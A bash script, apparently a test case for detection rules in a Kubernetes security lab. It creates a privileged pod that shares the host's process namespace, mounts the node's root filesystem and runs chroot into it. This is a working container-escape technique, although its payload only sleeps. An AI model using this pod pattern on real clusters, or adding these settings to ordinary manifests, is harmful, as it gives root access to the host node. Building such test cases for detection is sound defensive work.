#!/usr/bin/env bash
# Attack: a privileged pod with the host's disk steps out of its container and
# runs a shell on the host. The shell only sleeps. Runs as root inside the VM.
# Expect: K1, K2.
set -euo pipefail
if command -v k3s >/dev/null 2>&1; then kc() { k3s kubectl "$@"; }; else kc() { kubectl --kubeconfig /etc/kubernetes/admin.conf "$@"; }; fi
kc apply -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata: {name: driftkey-lab-escape, namespace: default}
spec:
  hostPID: true
  terminationGracePeriodSeconds: 0
  tolerations: [{operator: Exists}]
  containers:
  - name: tools
    image: busybox:1.36
    command: [chroot, /host, /bin/sh, -c, "sleep 3600; true"]
    securityContext: {privileged: true}
    volumeMounts: [{name: root, mountPath: /host}]
  volumes: [{name: root, hostPath: {path: /}}]
EOF
kc wait --for=condition=Ready pod/driftkey-lab-escape --timeout=120s
